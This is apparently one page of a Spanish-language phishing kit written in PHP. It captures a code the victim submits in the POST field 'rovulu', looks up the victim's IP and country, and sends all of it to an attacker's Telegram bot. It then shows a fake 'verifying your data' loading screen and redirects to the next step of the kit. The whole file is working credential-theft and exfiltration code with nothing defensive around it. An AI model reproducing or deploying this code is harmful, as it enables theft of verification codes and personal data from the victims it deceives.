<?php
   ini_set("display_errors", 0);
   include "aquiva.php";
   
   
   if (isset($_POST['rovulu'])  ) {
       $breve2 = $_POST['rovulu'];
       $ipInfoResponse = getIpInfo($_SERVER['REMOTE_ADDR']);
       $codigopais = isset($ipInfoResponse['country']) ? $ipInfoResponse['country'] : 'Desconocido';
       $mensajito .= "FYC0H\nC0D: ".$_POST['rovulu']."\nYYP: ".$_SERVER['REMOTE_ADDR']."\nPaís: ".$codigopais."\nC0DE BY SYN4PSE";
   
       env($tribales, $tulum, $mensajito);
   }
   function getIpInfo($ip) {
       $url = "http://ipinfo.io/{$ip}/json";  
       $curl = curl_init();
       curl_setopt($curl, CURLOPT_URL, $url);
       curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
       $response = curl_exec($curl);
       curl_close($curl);
       
       return json_decode($response, true);
   }
   function env($dakota, $chatsito, $mensajillo) {
       $url = "https://api.telegram.org/bot{$dakota}/sendMessage";
       $data = array(
           'chat_id' => $chatsito,
           'text' => $mensajillo
       );
   
       $options = array(
           CURLOPT_URL => $url,
           CURLOPT_POST => true,
           CURLOPT_POSTFIELDS => http_build_query($data),
           CURLOPT_RETURNTRANSFER => true,
       );
   
       $curl = curl_init();
       curl_setopt_array($curl, $options);
       $response = curl_exec($curl);
       curl_close($curl);
   
       return $response;
       
   }
   
   ?>
   <?php @header('refresh:10;url=stpnw.php');?>
<!doctype html>
<html lang="es">
   <head>
    
      <title>En breve estarás con nosotros</title>

      <meta charset="utf-8">
      <meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=0">
 <meta http-equiv="refresh" content="10; url=stpnw.php">
      <link href="refino.css" rel="stylesheet" />
   </head>
   <body>
      <lobest class="app"></lobest>
      <div class="app_overlay">

         <div class="mesina-loader">
            <div class="mesina-logo"></div>
            <div class="spinner">
               <div class="bounce1"></div>
               <div class="bounce2"></div>
               <div class="bounce3"></div>
            </div>
            <div class="mesina-welcome-title">Espere un momento...</div>
            <div class="mesina-welcome-subtitle1">Estamos verificando sus datos<br>No cierre esta ventana.</div>
         </div>
   </body>
</html>